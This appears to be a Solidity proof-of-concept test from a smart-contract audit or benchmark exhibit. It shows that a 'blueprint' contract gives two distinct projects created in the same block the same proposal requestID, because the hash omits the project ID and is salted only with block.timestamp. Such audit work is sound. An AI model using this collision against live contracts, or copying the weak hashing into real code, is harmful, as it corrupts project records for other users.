// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L02b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xBEEF);
        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        string memory rec = "eyJ0eXBlIjoiREEifQ==";
        string memory url = "https://example.com";

        vm.startPrank(user);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(pidA, rec, url);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(pidB, rec, url);
        vm.stopPrank();

        // requestID hash omits projectId and relies on block.timestamp as salt,
        // so two distinct projects created in the same block collide.
        assertEq(reqA, reqB, "proposal requestIDs did not collide");

        (, bytes32 storedA,) = blueprint.getProjectInfo(pidA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(pidB);
        assertEq(storedA, storedB, "projects do not share the same requestProposalID");
    }
}

